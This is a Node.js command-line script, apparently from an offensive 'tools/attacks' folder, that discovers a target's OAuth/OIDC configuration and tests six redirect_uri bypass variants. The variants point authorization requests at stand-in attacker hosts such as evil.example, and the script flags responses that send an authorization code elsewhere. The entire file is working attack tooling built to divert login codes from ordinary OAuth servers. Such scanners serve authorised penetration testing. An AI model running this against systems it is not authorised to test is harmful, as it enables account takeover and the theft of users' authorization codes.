#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_oauth_scan.mjs — OAuth/OIDC 配置发现 + redirect_uri 绕过测试
// 用法: node tools/attacks/web_oauth_scan.mjs <authorize_or_base_url> [--redirect-uri https://example.com/cb] [--json]
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";
const args = process.argv.slice(2);
const target = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
let redirectUri = "";
const ri = args.indexOf("--redirect-uri"); if (ri >= 0) redirectUri = args[ri + 1] || "";
if (!target) { console.error("用法: node tools/attacks/web_oauth_scan.mjs <url> [--redirect-uri uri] [--json]"); process.exit(2); }
let u; try { u = new URL(target); } catch { console.error("invalid url"); process.exit(2); }

let authorize = target;
let discovery = null;
let authMethods = null;
try {
  const d = await fetch(u.origin + "/.well-known/openid-configuration", { headers: { "user-agent": UA }, signal: AbortSignal.timeout(10000) });
  if (d.ok) {
    const ct = d.headers.get("content-type") || "";
    if (ct.includes("json")) {
      discovery = await d.json();
      if (discovery.authorization_endpoint) authorize = discovery.authorization_endpoint;
      authMethods = discovery.token_endpoint_auth_methods_supported || null;
    }
  }
} catch {}

const authUrl = new URL(authorize);
const original = redirectUri || authUrl.searchParams.get("redirect_uri") || u.origin + "/callback";
const parsedOrig = new URL(original);
const variants = [
  { name: "subdomain", uri: parsedOrig.protocol + "//evil." + parsedOrig.host + parsedOrig.pathname },
  { name: "suffix", uri: parsedOrig.protocol + "//" + parsedOrig.host + ".evil.example" + parsedOrig.pathname },
  { name: "userinfo-at", uri: parsedOrig.protocol + "//" + parsedOrig.host + "@evil.example" + parsedOrig.pathname },
  { name: "path-traversal", uri: original + "/../../evil" },
  { name: "double-slash", uri: parsedOrig.protocol + "//evil.example" + parsedOrig.pathname },
  { name: "fragment", uri: original + "#@evil.example" },
];
const findings = [];
const attempts = [];
for (const v of variants) {
  const t = new URL(authUrl.toString());
  t.searchParams.set("redirect_uri", v.uri);
  if (!t.searchParams.get("response_type")) t.searchParams.set("response_type", "code");
  let status = 0, location = "", text = "";
  try {
    const res = await fetch(t.toString(), { redirect: "manual", headers: { "user-agent": UA }, signal: AbortSignal.timeout(10000) });
    status = res.status; location = res.headers.get("location") || ""; text = await res.text();
  } catch {}
  const locHost = (() => { try { return new URL(location, u.origin).host; } catch { return ""; } })();
  const evilHost = "evil." + parsedOrig.host || "evil.example";
  const redirectedToEvil = location && (location.includes("evil.") || location.includes("@evil.example") || location.includes("evil.example"));
  const gotCodeToOther = /(?:^|[?&])code=/.test(location) && locHost !== parsedOrig.host && locHost !== "";
  attempts.push({ variant: v.name, uri: v.uri, status, location: location.slice(0, 150), redirectedToEvil, gotCodeToOther });
  if (redirectedToEvil || gotCodeToOther) findings.push({ type: "open-redirect/redirect_uri-bypass", variant: v.name, uri: v.uri, status, location: location.slice(0, 160) });
}
const out = { target, authorize, discovery: Boolean(discovery), issuer: discovery ? discovery.issuer : null, tokenAuthMethods: authMethods, originalRedirect: original, attempts, findings, verdict: findings.length ? "redirect-bypass-suspect" : "no-finding" };
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`OAUTH-SCAN ${target} authorize=${authorize} discovery=${out.discovery} findings=${findings.length}`);
  for (const f of findings) console.log(`  [HIT?] ${f.variant} -> ${f.location}`);
}
